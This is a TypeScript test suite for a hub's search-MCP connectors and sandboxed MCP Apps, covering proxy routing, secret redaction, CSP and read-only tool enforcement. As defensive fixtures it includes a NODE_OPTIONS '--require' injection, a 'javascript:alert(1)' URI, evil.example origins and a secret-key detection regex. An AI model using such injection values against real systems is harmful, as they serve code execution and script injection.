      const fl = classifySearchMcpError(e).failure;
      mo(fl, exp);
      expect(js(fl)).not.toContain("fix-sec");
    }
    const http = vi.fn();
    await rej(withSearchMcp({ plan: mkPlan("tavily"), fetch: http }, async () => null),
      { failure: { kind: "auth" } });
    await rej(withSearchMcp({ plan: mkPlan("exa", "https://u:p@mcp.example.com/mcp"), fetch: http },
      async () => null), { failure: { kind: "invalid_request" } });
    expect(http).not.toHaveBeenCalled();
    for (const [hasLen, ct] of [[false, "application/json"], [true, "application/json"], [false,
      "text/event-stream"]] as const) {
      let cancelled = false;
      const pulls: number[] = [];
      const bigFetch: typeof fetch = async () => {
        const idx = pulls.push(0) - 1;
        const stream = new ReadableStream<Uint8Array>({
          pull(c) {
            pulls[idx] = (pulls[idx] ?? 0) + 1;
            c.enqueue(new Uint8Array(512 * 1024));
          },
          cancel() { cancelled = true; },
        });
        return new Response(stream, { headers: { "content-type": ct,
          ...(hasLen ? { "content-length": "3000000" } : {}) } });
      };
      await rej(withSearchMcp({ plan: mkPlan("exa", EXA), fetch: bigFetch }, async () => null),
        { failure: { kind: "upstream" } });
      eq([cancelled, Math.max(...pulls) <= 7], [true, true]);
    }
  });

  it("Brave/Duck stdio env isolation, NO_PROXY, official servers & proxy boot", async () => {
    stubEnv({ OPENAI_API_KEY: "u", BRAVE_API_KEY: "o", PI_CODING_AGENT_DIR: "/g/pi",
      NODE_OPTIONS: "--require /x.js", HOME: "/h" });
    const brave = searchMcpStdioEnvironment({ plan: mkPlan("brave"), apiKey: "active-key" });
    mo(brave, { BRAVE_API_KEY: "active-key", BRAVE_MCP_TRANSPORT: "stdio",
      BRAVE_MCP_ENABLED_TOOLS: "brave_llm_context brave_web_search", HOME: "" });
    eq([brave.OPENAI_API_KEY, brave.PI_CODING_AGENT_DIR, brave.NODE_OPTIONS], [undefined, undefined,
      undefined]);
    const duck = searchMcpStdioEnvironment({ plan: mkPlan("duckduckgo") }, "/c/pi");
    eq([duck.PI_CODING_AGENT_DIR, duck.BRAVE_API_KEY, duck.OPENAI_API_KEY, process.env.PI_CODING_AGENT_DIR],
      ["/c/pi", undefined, undefined, "/g/pi"]);
    stubEnv({ HTTPS_PROXY: "http://127.0.0.1:9999", https_proxy: "", NO_PROXY: "example.com",
      no_proxy: "" });
    eq([duckProxyForTarget("https://example.com/a"), duckProxyForTarget("https://duckduckgo.com/")], ["",
      "http://127.0.0.1:9999/"]);
    const bNames = await withSearchMcp({ plan: mkPlan("brave"), apiKey: "dummy" }, async (s) => {
      has(s.tools.find((t) => t.name === "brave_llm_context")?.inputSchema.required, "query");
      return s.tools.map((t) => t.name);
    });
    eq(bNames.sort(), ["brave_llm_context", "brave_web_search"]);
    const dir = useTempDir("kmd-");
    const dNames = await withSearchMcp({ plan: mkPlan("duckduckgo"), stateDir: dir },
      async (s) => s.tools.map((t) => t.name));
    eq(dNames, expect.arrayContaining(["web_search", "fetch_content", "get_search_content"]));
    const cfg = path.join(dir, "search-mcp", "duckduckgo", "mcp-fixture", "web-search.json");
    const raw = await fsp.readFile(cfg, "utf8");
    mo(jp(raw), {
      allowBrowserCookies: false, ssrf: { trustEnvProxy: false, allowRanges: [] }, provider: "duckduckgo",
      webSearch: { allowedProviders: ["duckduckgo"] }, searchRouting: { providers: ["duckduckgo"] },
      fetchRouting: { providers: ["http"], allowRemoteHostedProviders: false },
      githubClone: { enabled: false }, githubPrIssue: { enabled: false }, geminiWeb: { enabled: false }, image: { enabled: false },
    });
    expect(raw).not.toMatch(/apiKey|cookie|native|auto/);
    eq([(await fsp.stat(cfg)).mode & 0o777,
      (await fsp.readdir(path.dirname(cfg))).some((n) => n.endsWith(".tmp"))], [0o600, false]);
    const probe = path.join(dir, "probe.mjs");
    await fsp.writeFile(probe, 'process.stdout.write(await (await fetch("http://search-probe.example/probe")).text());');
    const origin = await createMockHttpServer(() => "proxied-stdio-result");
    const proxy = createServer();
    const tunnels: string[] = [];
    proxy.on("connect", (req, sock, head) => {
      tunnels.push(req.url!);
      const up = connect(origin.port, "127.0.0.1");
      registerCleanup(() => up.destroy());
      up.on("error", () => sock.destroy());
      sock.on("error", () => up.destroy());
      up.on("connect", () => {
        sock.write("HTTP/1.1 200 Connection Established\r\n\r\n");
        if (head.length) up.write(head);
        up.pipe(sock);
        sock.pipe(up);
      });
    });
    const proxyPort = await listenServer(proxy);
    const req = createRequire(import.meta.url);
    const origFetch = globalThis.fetch;
    const pEnv = { ...searchMcpStdioEnvironment({ plan: mkPlan("brave"), apiKey: "fake" }),
      ...blankEnv("http_proxy HTTPS_PROXY https_proxy ALL_PROXY all_proxy NO_PROXY no_proxy"),
      HTTP_PROXY: `http://127.0.0.1:${proxyPort}` };
    const out = await promisify(execFile)(process.execPath, ["--import", req.resolve("tsx"),
      path.resolve("packages/hub/src/search-mcp-stdio.ts"), probe], { env: pEnv, timeout: 10_000 });
    eq([out.stdout, tunnels, globalThis.fetch === origFetch], ["proxied-stdio-result",
      ["search-probe.example:80"], true]);
  }, 25_000);

  it("persists cited search evidence across Hub restart & empty results healthy", async () => {
    isolateEnv();
    const realFetch = globalThis.fetch;
    vi.spyOn(globalThis, "fetch").mockImplementation((i, init) => {
      const h = new URL(i instanceof Request ? i.url : String(i)).hostname;
      if (h !== "127.0.0.1" && h !== "localhost" && h !== "[::1]") throw new Error("Local only");
      return realFetch(i, init);
    });
    const [url, body] = ["https://example.com/verified-doc", "Verified API behavior and recovery."];
    const [S, N] = [{ type: "string" }, { type: "number" }];
    const mkS = (properties: Rec) => ({ type: "object", additionalProperties: false, properties,
      required: Object.keys(properties) });
    let emptyMode = false;
    const mcp = await startSearchMcpFixture({
      tools: [{ name: "web_search_exa", inputSchema: mkS({ query: S, objective: S, numResults: N }) },
        { name: "web_fetch_exa", inputSchema: mkS({ urls: { type: "array", items: S }, maxCharacters: N }) }],
      onCall: (name, args) => {
        if (emptyMode) return tRes("No", { structuredContent: { results: [] } });
        if (name === "web_search_exa") {
          eq(args.query, "verified API behavior");
          return tRes("S", { structuredContent: { results: [{ title: "Verified doc", url,
            text: "Brief excerpt." }] } });
        }
        eq(args.urls, [url]);
        return tRes("F", { structuredContent: { results: [{ title: "Verified doc", url, text: body }] } });
      },
    });
    registerCleanup(() => mcp.close());
    const stateDir = useTempDir("kmc-");
    const answer = `见 [Verified doc](${url})。`;
    const f = await createHubFixture({
      prefix: "kmc-", modelId: "conv-m", config: { stateDir, workerEnvIds: [] },
      orchestrator: [
        () => toolTurn("web_search", { query: "verified API behavior" }),
        (ctx) => {
          has(allToolResultsText(ctx, "web_search"), "Brief excerpt.");
          return toolTurn("web_fetch", { url });
        },
        (ctx) => {
          has(allToolResultsText(ctx, "web_fetch"), body);
          return textTurn(answer);
        },
      ],
    });
    for (const p of (await f.hub.search.snapshot()).plans) await f.hub.search.remove(p.id, p.revision);
    const plan = await f.hub.search.configure({ name: "Local MCP", adapter: "exa", baseUrl: mcp.url });
    eq((await sendAndWait(f.hub, "搜索 API 并提供来源")).status, "done");
    const final = await waitFor<ChatDisplayItem>(async () => {
      const v = await f.hub.getTopicView("root");
      if (v.live.busy) return false as unknown as ChatDisplayItem;
      const hit = v.messages.find((m) => m.text === answer);
      return hit?.sources?.length ? hit : (false as unknown as ChatDisplayItem);
    }, 5_000);
    mo(final, { role: "assistant", sources: [{ title: "Verified doc", url }] });
    eq(mcp.calls.map((c) => c.name), ["web_search_exa", "web_fetch_exa"]);
    await vi.waitFor(() => eq(mcp.activeSessions, 0));
    await f.close();
    const re = await createHubFixture({ prefix: "kmcr-", modelId: "conv-m", config: { stateDir,
      workerEnvIds: [] } });
    mo((await re.hub.getTopicView("root")).messages.find((m) => m.id === final.id), { text: answer,
      sources: final.sources });
    eq(mcp.calls.length, 2);
    emptyMode = true;
    const lat = (await re.hub.search.snapshot()).plans.find((p) => p.id === plan.id)!;
    eq((await re.hub.search.test(lat.id, lat.revision)).sources, []);
    const snap = (await re.hub.search.snapshot()).plans.find((p) => p.id === plan.id);
    mo(snap, { status: "ready" });
    expect(snap).not.toHaveProperty("failure");
    eq([(await re.hub.search.search({ query: "none" })).sources, mcp.calls.length], [[], 4]);
    await vi.waitFor(() => eq(mcp.activeSessions, 0));
  });
});

describe("Read-only inline MCP Apps & sandbox proxy security", () => {
  const SEN = "sk-test-sentinel-mcp-app-secret-8899";
  const [GM, AOR, AP] = ["get_metrics", "app_only_refresh", "/api/mcp-apps"];
  const [DASH, BAD_M, BIG_M] = ["ui://metrics/dashboard", "ui://metrics/wrong-mime",
    "ui://metrics/oversized"];
  const openView = (api: HubApiClient, cid: string, uri = DASH, tool = GM, extra: Rec = {}) =>
    api.post<{ view: McpAppViewSession; code?: string }>(`${AP}/views`, { connectionId: cid, resourceUri: uri, toolName: tool, ...extra });

  function mockAppServer(onSlow?: (a: Rec) => Promise<unknown>) {
    const initCaps: Rec[] = [];
    const specs: Array<[string, string, boolean, string[], string?]> = [
      [GM, `Metrics (${SEN})`, true, ["model", "app"], DASH], [AOR, "Refresh", true, ["app"]],
      ["model_only_lookup", "Lookup", true, ["model"]], ["write_record", "Write", false, ["model", "app"]],
      ["delete_sneaky", "Delete", true, ["app"]], ["slow_query", "Slow", true, ["app"]],
      ["get_wrong_mime_view", "Bad", true, ["model", "app"], BAD_M], ["get_oversized_view", "Big", true,
        ["model", "app"], BIG_M],
    ];
    const tools: Tool[] = specs.map(([name, title, ro, visibility, uri]) => ({
      name, title, description: title, inputSchema: { type: "object", properties: {} },
      annotations: { readOnlyHint: ro,
        destructiveHint: false }, _meta: { ui: { ...(uri ? { resourceUri: uri } : {}), visibility } },
    }));
    const resources = {
      [DASH]: { mimeType: MIME, text: `<!doctype html><body>UI (${SEN})</body>` },
      [BAD_M]: { mimeType: "text/html", text: "<h1>Bad</h1>" },
      [BIG_M]: { mimeType: MIME, text: `<!doctype html>${"A".repeat(MAX_B + 1024)}` },
    };
    const createTransport = () => mockMcp({
      name: "mock-app", protocolVersion: "2025-11-25",
      capabilities: { tools: { listChanged: true }, resources: {}, extensions: { [EXT]: {} } },
      onInit: (c) => initCaps.push(c), getTools: () => tools, resources,
      onCall: (name, a) => {
        if (name === GM) return tRes(`CPU 42%, MEM 61% (${SEN})`, { structuredContent: { cpuPercent: 42, memoryPercent: 61, note: SEN, series: [12, 34, 42] } });
        if (name === AOR) return tRes(`Ref ${String(a.cursor ?? "0")}`, { structuredContent: { refreshed: true, cursor: a.cursor ?? "0", leaked: SEN } });
        return name === "slow_query" && onSlow ? onSlow(a) : tRes(`ok:${name}`);
      },
    }).client;
    return { createTransport, initCaps };
  }

  async function openAppsHub(mock: ReturnType<typeof mockAppServer>) {
    isolateEnv();
    const dir = useTempDir("kma-");
    const vault = mkVault(dir);
    const cm = new KuloConnections({ stateDir: dir, vault,
      mcpTransportFactory: () => mock.createTransport() });
    await cm.initialize();
    const f = await createHubFixture({
      prefix: "kma-", provider: "faux-apps", modelId: "m", config: { stateDir: dir, workerEnvIds: [] },
      hubInit: { connectionManager: cm, connectionVault: vault }, http: { enableMcpAppSandboxProxy: true },
    });
    return { hub: f.hub, server: f.server!, api: f.api!, cm };
  }

  it("MIME, ui:// URIs, visibility, host read-only & Electron CSP", () => {
    eq(["text/html;profile=mcp-app", "text/html; profile=mcp-app", "text/html", "text/html; charset=utf-8",
      "application/javascript"].map(isStrictMcpAppMimeType), [true, true, false, false, false]);
    eq([DASH, "https://evil.example/a.html", "javascript:alert(1)", "ui://"].map(isValidMcpAppResourceUri),
      [true, false, false, false]);
    eq(extractMcpToolUiMeta({ ui: { resourceUri: "ui://a/b", visibility: ["app"] } }),
      { resourceUri: "ui://a/b", visibility: ["app"] });
    eq([
      isMcpToolVisibleToModel({ ui: { visibility: ["app"] } }), isMcpToolVisibleToModel({ ui: { visibility: ["model"] } }),
      isMcpToolVisibleToModel(undefined), isMcpToolVisibleToApp({ ui: { visibility: ["model"] } }),
      isMcpToolVisibleToApp({ ui: { visibility: ["app"] } }), isMcpToolVisibleToApp(undefined),
    ], [false, true, true, false, true, true]);
    for (const malformed of [
      { ui: { resourceUri: "ui://a/b", visibility: "app" } },
      { ui: { resourceUri: "ui://a/b", visibility: { 0: "app" } } },
      { ui: { visibility: null } },
      { ui: { visibility: 42 } },
    ]) {
      eq([isMcpToolVisibleToModel(malformed), isMcpToolVisibleToApp(malformed)], [false, false]);
    }
    eq([mkT(GM, RO), mkT(AOR, RO), mkT("write_record", RW), mkT("delete_sneaky", RO), mkT(GM, { ...RO,
      destructiveHint: true })].map(isHostApprovedReadOnlyMcpAppTool), [true, true, false, false, false]);
    const [rO, sO] = ["http://127.0.0.1:7799", "http://127.0.0.1:54321"];
    const csp = desktopContentSecurityPolicy("<script>1</script>", rO, false, { mcpAppSandboxOrigin: sO });
    const dirs = Object.fromEntries(csp.split(";").map((d) => {
      const [n, ...rest] = d.trim().split(/\s+/);
      return [n!, rest.join(" ")];
    }));
    eq([dirs["frame-src"], dirs["script-src"]?.includes("'unsafe-inline'"), dirs["object-src"]],
      [`'self' about: ${sO}`, false, "'none'"]);
    for (const bad of [rO, "https://evil.example"]) has(desktopContentSecurityPolicy("", rO, false,
      { mcpAppSandboxOrigin: bad }), "frame-src 'self' about:;");
    const mf = { origin: rO };
    for (const [url, frame, method, ok] of [
      [`${rO}${AP}/views`, mf, "POST", true], [`${sO}/mcp-app-sandbox`, mf, "GET", false],
      [`${rO}${AP}/call`, { origin: sO }, "POST", false], [`${rO}${AP}/call`, { origin: "null" }, "POST", false],
    ] as Array<[string, { origin: string }, string, boolean]>) {
      eq(shouldAuthorizeDesktopRequest({ url, webContentsId: 7, frame, method }, rO, 7, mf), ok);
    }
  });

  it("UI opt-in, app-only hiding, View/LLM redaction & persistence", async () => {
    const vSec = "vault-secret-token-xyz-774411";
    const mock = mockAppServer();
    const { hub, server, api, cm } = await openAppsHub(mock);
    cm.rememberSecrets([vSec]);
    const plain = await cm.save(mcpReq("Plain", "https://m.test/mcp"));
    await cm.test(plain.id);
    eq([plain.mcpAppsEnabled, mock.initCaps.at(-1)?.extensions], [undefined, undefined]);
    const uiOpt = { mcpAppsEnabled: true };
    await rThr(cm.save(mcpReq(`M (${SEN})`, "https://ui.test/mcp", uiOpt)));
    const appC = await cm.save(mcpReq("Metrics", "https://ui.test/mcp", uiOpt));
    const tested = await cm.test(appC.id);
    eq([appC.mcpAppsEnabled, tested.connection.status], [true, "verified"]);
    mo(mock.initCaps.at(-1), { extensions: { [EXT]: { mimeTypes: [MIME] } } });
    const names = tested.connection.mcpTools?.map((t) => t.name) ?? [];
    eq([names.includes(AOR), names.includes(GM)], [false, true]);
    cm.grant("conv:t", 0, [appC.id]);
    const listR = await cm.use("conv:t", 0, appC.id, mList());
    const lTools = (jp(listR.output) as { tools: Array<{ name: string; uiResourceUri?: string }> }).tools;
    eq([lTools.some((t) => t.name === AOR), lTools.find((t) => t.name === GM)?.uiResourceUri], [false,
      DASH]);
    await rej(cm.use("conv:t", 0, appC.id, mCall(AOR)), { status: 403,
      code: "connection_mcp_tool_app_only" });
    const useRes = (await hub.connections.use({ kind: "orchestrator", conversationId: 1 },
      { connectionId: appC.id, operation: mCall(GM, { range: "1h" }) },
      {} as never)) as { kind: "mcp"; output: string; mcpApp?: Rec & { title?: string; resultRef?: string } };
    has(useRes.output, "CPU 42%, MEM 61%");
    expect(useRes.output).not.toMatch(new RegExp(`${SEN}|<!doctype html>`));
    mo(useRes.mcpApp, { readOnly: true, resourceUri: DASH });
    eq([useRes.mcpApp?.title?.includes(SEN) ?? false,
      Object.keys(useRes.mcpApp!).some((k) => /token|secret|password|apikey/i.test(k))], [false, false]);
    const mkE = (id: number, kind: string, model: unknown[]) => ({ id, kind, model, data: {} }) as never;
    const tr = { role: "toolResult", toolCallId: "c1", toolName: "kulo_connection_use", isError: false,
      content: [{ type: "text", text: useRes.output }], details: { kind: "mcp", output: useRes.output,
      mcpApp: useRes.mcpApp } };
    const tc = { type: "toolCall", id: "c1", name: "kulo_connection_use",
      arguments: { connection_id: appC.id, operation: "mcp", action: "call_tool" } };
    const projected = extractDisplayMessages([
      mkE(1, UserEntry.kind, [{ role: "user", content: "show" }]), mkE(2, AssistantEntry.kind,
        [{ role: "assistant", content: [tc] }]),
      mkE(3, ToolResultEntry.kind, [tr]), mkE(4, AssistantEntry.kind, [{ role: "assistant",
        content: [{ type: "text", text: "CPU 42%。" }] }]),
    ]);
    const aMsg = projected.find((m) => m.id === 4);
    const part = aMsg?.parts?.find((p) => p.type === "mcp-app");
    eq([aMsg?.text, part?.type === "mcp-app" ? part.mcpApp.connectionId : null], ["CPU 42%。", appC.id]);
    if (part?.type === "mcp-app") has(messagePartFallback(part), "Metrics");
    const vRes = await openView(api, appC.id, DASH, GM, { title: useRes.mcpApp?.title,
      resultRef: useRes.mcpApp?.resultRef, expectedRevision: appC.revision });
    const { view } = vRes.data;
    eq([vRes.status, /^mcpv_/.test(view.viewId), /^mcps_/.test(view.sessionHandle),
      Object.keys(view).some((k) => /token|secret/i.test(k)), view.sandboxOrigin !== new URL(server.url).origin,
      view.sandboxUrl.includes("token="), js(view.initialToolResult).includes(SEN)], [201, true, true, false,
      true, false, false]);
    mo(view.initialToolResult?.structuredContent, { cpuPercent: 42, memoryPercent: 61, series: [12, 34,
      42] });
    const rRes = await api.post<{ resource: McpAppResourcePayload }>(`${AP}/resource`, { viewId: view.viewId, uri: DASH });
    eq([rRes.status, rRes.data.resource.mimeType, rRes.data.resource.html.includes("UI"),
      rRes.data.resource.html.includes(SEN)], [200, MIME, true, false]);
    const rec = hub.mcpApps.recordToolResult({
      connectionId: appC.id, connectionName: `M ${SEN} ${vSec}`, connectionRevision: appC.revision, toolName: GM,
      title: `D ${SEN} ${vSec}`, resourceUri: DASH, readOnly: true, viewResult: tRes(`v ${SEN} ${vSec}`, { structuredContent: { n: `${SEN}:${vSec}` } }) as never,
    });
    for (const s of [SEN, vSec]) expect(`${rec.connectionName} ${rec.title}`).not.toContain(s);
    await expect(hub.harness.commit(async (tx) => {
      await tx.appendEntry(ToolResultEntry, 1 as never, { model: [{ ...tr, toolCallId: "cr",
        content: [{ type: "text", text: "ok" }], details: { kind: "mcp", output: "ok", mcpApp: rec } }],
        data: {} } as never);
    }, {} as never)).resolves.not.toThrow();
  });

  it("sandbox proxy, ?token=/MIME/size/aggregator blocks, concurrency & invalidation", async () => {
    const releaseSlow: Array<() => void> = [];
    const mock = mockAppServer(() => new Promise((r) => { releaseSlow.push(() => r(tRes("slow",
      { structuredContent: { ok: true } }))); }));
    const { hub, server, api, cm } = await openAppsHub(mock);
    const pRes = (viewId: string) => api.post(`${AP}/resource`, { viewId });
    const call = (viewId: string, toolName: string,
      args: Rec = {}) => api.post<{ call: McpAppToolCallResponse; code?: string }>(`${AP}/call`, { viewId, toolName, arguments: args });
    const cfg = await api.get<McpAppSandboxConfig>(`${AP}/config`);
    mo(cfg, { status: 200, data: { enabled: true, protocolVersion: VER } });
    expect(cfg.data.sandboxOrigin).not.toBe(new URL(server.url).origin);
    const idx = await fetch(`${server.url}/`);
    if (idx.status === 200) has(idx.headers.get("content-security-policy") ?? "",
      `frame-src 'self' about: ${cfg.data.sandboxOrigin}`);
    const proxy = await fetch(cfg.data.sandboxUrl!);
    eq([proxy.status, proxy.headers.get("set-cookie"), proxy.headers.get("referrer-policy")], [200, null,
      "no-referrer"]);
    const csp = proxy.headers.get("content-security-policy") ?? "";
    for (const p of ["default-src 'none'", "connect-src 'none'", "form-action 'none'", "frame-ancestors",
      new URL(server.url).origin]) has(csp, p);
    expect(csp).not.toContain("frame-ancestors *");
    const html = await proxy.text();
    eq([html.includes('frame.setAttribute("sandbox", "allow-scripts")'), html.includes("allow-same-origin"),
      html.includes(TOK)], [true, false, false]);
    has(buildMcpAppSandboxProxyHtml([server.url]), MCP_APP_INNER_SANDBOX_CSP.slice(0, 32));
    eq((await fetch(`${cfg.data.sandboxUrl}?token=${TOK}`)).status, 400);
    mo(await api.get(`${AP}/config?token=${encodeURIComponent(TOK)}`, { token: null }), { status: 401, data: { code: "mcp_app_bearer_required" } });
    eq((await api.get(`${AP}/config`, { headers: { "Sec-Fetch-Site": "cross-site" } })).status, 403);
    const aggErr = { status: 403, code: "connection_mcp_apps_aggregator_forbidden" };
    await rej(cm.save(mcpReq("Zapier", "https://mcp.zapier.com/api/v1/connect", { mcpPresetId: "zapier",
      mcpAppsEnabled: true })), aggErr);
    const compBase = {
      name: "Composio", kind: "mcp" as const, category: "app" as const, mcpTransport: "http" as const,
      mcpPresetId: "composio", url: "https://backend.composio.dev/api/v3.1", mcpAuthMode: "header" as const,
      headerName: "x-api-key", mcpComposioUserId: "kulo_0123456789abcdef0123456789abcdef",
      mcpComposioSessionId: "sess_12345678", secrets: { apiKey: "comp-key-123456" },
    };
    await rej(cm.saveComposioSession({ ...compBase, mcpAppsEnabled: true }), aggErr);
    const savedComp = await cm.saveComposioSession(compBase);
    mo(await openView(api, savedComp.id), { status: 403, data: { code: "mcp_app_aggregator_forbidden" } });
    const optOut = await cm.save(mcpReq("Opt-out", "https://plain.test/mcp"));
    mo(await openView(api, optOut.id), { status: 403, data: { code: "mcp_app_not_enabled" } });
    const conn = await cm.save(mcpReq("Enabled", "https://enabled.test/mcp", { mcpAppsEnabled: true }));
    for (const [uri, tool, status, code] of [
      [BAD_M, "get_wrong_mime_view", 415, "connection_mcp_app_invalid_mime"],
      [BIG_M, "get_oversized_view", 413, "connection_mcp_app_resource_too_large"],
    ] as const) mo(await pRes((await openView(api, conn.id, uri, tool)).data.view.viewId), { status,
      data: { code } });
    const vid = (await openView(api, conn.id)).data.view.viewId;
    const ok = await call(vid, AOR, { cursor: "42" });
    eq([ok.status, js(ok.data.call.result).includes(SEN)], [200, false]);
    mo(ok.data.call.result.structuredContent, { refreshed: true, cursor: "42" });
    for (const [tool, code] of [
      ["write_record", "connection_mcp_app_write_forbidden"], ["delete_sneaky",
        "connection_mcp_app_write_forbidden"],
      ["model_only_lookup", "connection_mcp_app_tool_visibility_denied"],
    ] as const) mo(await call(vid, tool), { status: 403, data: { code } });
    const inFlight = [1, 2, 3, 4].map((slot) => call(vid, "slow_query", { slot }));
    await vi.waitFor(() => eq(releaseSlow.length, 4));
    mo(await call(vid, "slow_query", { slot: 5 }), { status: 429,
      data: { code: "mcp_app_concurrency_limit" } });
    for (const r of releaseSlow.splice(0)) r();
    eq((await Promise.all(inFlight)).every((r) => r.status === 200), true);
    expect(() => hub.mcpApps.closeView("foreign", vid)).toThrowError(/无权关闭/);
    await rej(hub.mcpApps.callTool("foreign", { viewId: vid, toolName: AOR }), { status: 403,
      code: "mcp_app_view_forbidden" });
    mo(await api.del(`${AP}/views/${encodeURIComponent(vid)}`), { status: 200, data: { closed: true } });
    eq((await call(vid, AOR)).status, 410);
    const v2 = (await openView(api, conn.id)).data.view;
    const rev2 = await cm.save({ ...conn, name: "Enabled v2", id: conn.id,
      expectedRevision: conn.revision });
    mo(await call(v2.viewId, AOR), { status: 410, data: { code: "mcp_app_view_invalidated" } });
    const v3 = (await openView(api, rev2.id)).data.view;
    await cm.save({ ...rev2, mcpAppsEnabled: false, id: rev2.id, expectedRevision: rev2.revision });
    eq((await pRes(v3.viewId)).status, 410);
  });
});
